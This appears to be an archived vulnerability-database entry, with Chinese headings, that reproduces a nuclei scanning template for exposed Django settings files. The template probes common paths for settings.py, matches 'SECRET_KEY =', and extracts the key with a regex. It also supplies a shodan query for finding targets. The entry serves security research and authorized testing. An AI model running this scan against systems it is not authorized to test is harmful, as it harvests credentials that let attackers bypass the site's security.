---
title: 'django-secret-key: Django Secret Key Exposure'
cve: ''
severity: 高危
type: ''
vendor: djangoproject
product: django-secret-key
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/files/django-secret-key.yaml
biupoc_url: https://poc.biu.life/ti/jxP9La7Tw9ltWjcdIfbgu5MnuVsLY_jo6eakyn0g-pKhWaudmjqqWlRDFgKHDeXe1lmDzH6vbow8p0_8mBw
references:
- https://docs.escape.tech/documentation/platform/vulnerabilities/django_secret_key/
- https://pentest-tools.com/vulnerabilities-exploits/django-secret-key-exposure_25857
- https://medium.com/@anas-issath/the-django-secret-key-your-apps-most-dangerous-leak-e59d627fba52
- https://github.com/HumanSignal/label-studio/security/advisories/GHSA-f475-x83m-rx5m
- https://www.freecodecamp.org/news/how-to-change-your-django-secret-key-without-breaking-your-app/
- https://docs.gitguardian.com/secrets-detection/detectors/specifics/django_secret_key
- https://www.invicti.com/web-application-vulnerabilities/django-weak-secret-key
- https://adamj.eu/tech/2024/08/30/django-rotate-secret-key/
- https://www.gitguardian.com/remediation/django-secret-key
- https://cheatsheetseries.owasp.org/cheatsheets/Django_Security_Cheat_Sheet.html
---

# django-secret-key: Django Secret Key Exposure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/jxP9La7Tw9ltWjcdIfbgu5MnuVsLY_jo6eakyn0g-pKhWaudmjqqWlRDFgKHDeXe1lmDzH6vbow8p0_8mBw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：django-secret-key
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The Django settings.py file containing a secret key was discovered. An attacker may use the secret key to bypass many security mechanisms and potentially obtain other sensitive configuration information (such as database password) from the settings file.

## PoC

```yaml
id: django-secret-key

info:
  name: Django Secret Key Exposure
  author: geeknik,DhiyaneshDk
  severity: high
  description: |
    The Django settings.py file containing a secret key was discovered. An attacker may use the secret key to bypass many security mechanisms and potentially obtain other sensitive configuration information (such as database password) from the settings file.
  reference:
    - https://docs.gitguardian.com/secrets-detection/detectors/specifics/django_secret_key
  classification:
    cpe: cpe:2.3:a:djangoproject:django:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 7
    vendor: djangoproject
    product: django
    shodan-query: html:settings.py
    comments: 'This template downloads the manage.py file to check whether it contains line such as: `os.environ.setdefault("DJANGO_SETTINGS_MODULE", "APP_NAME.settings")` if it does, we extract the APP_NAME to know in what folder to look for the settings.py file.'
  tags: django,exposure,files,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/manage.py"
      - "{{BaseURL}}/settings.py"
      - "{{BaseURL}}/app/settings.py"
      - "{{BaseURL}}/django/settings.py"
      - "{{BaseURL}}/settings/settings.py"
      - "{{BaseURL}}/web/settings/settings.py"
      - "{{BaseURL}}/{{app_name}}/settings.py"

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "SECRET_KEY ="

      - type: word
        part: header
        words:
          - "text/html"
        negative: true

      - type: status
        status:
          - 200

    extractors:
      - type: regex
        part: body
        group: 1
        regex:
          - '"DJANGO_SECRET_KEY", "(.*)"'

      - type: regex
        part: body
        internal: true
        name: app_name
        group: 1
        regex:
          - "os.environ.setdefault\\([\"']DJANGO_SETTINGS_MODULE[\"'],\\s[\"']([a-zA-Z-_0-9]*).settings[\"']\\)"
# digest: 4a0a00473045022100a6a8ee3248ac72cd1dcfdca270d33586477953a8c3da4e2056cdeb40857fb19902202e6c799dedee7b91ee6c662ccaf2d613c644e593f90784d0f094cf6a7473dee4:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_django-secret-key-django-secret-key-exposure.yaml`](../../pocs/2025/2025_django-secret-key-django-secret-key-exposure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/files/django-secret-key.yaml
- https://docs.escape.tech/documentation/platform/vulnerabilities/django_secret_key/
- https://pentest-tools.com/vulnerabilities-exploits/django-secret-key-exposure_25857
- https://medium.com/@anas-issath/the-django-secret-key-your-apps-most-dangerous-leak-e59d627fba52
- https://github.com/HumanSignal/label-studio/security/advisories/GHSA-f475-x83m-rx5m
- https://www.freecodecamp.org/news/how-to-change-your-django-secret-key-without-breaking-your-app/
- https://docs.gitguardian.com/secrets-detection/detectors/specifics/django_secret_key
- https://www.invicti.com/web-application-vulnerabilities/django-weak-secret-key
- https://adamj.eu/tech/2024/08/30/django-rotate-secret-key/
- https://www.gitguardian.com/remediation/django-secret-key
- https://cheatsheetseries.owasp.org/cheatsheets/Django_Security_Cheat_Sheet.html
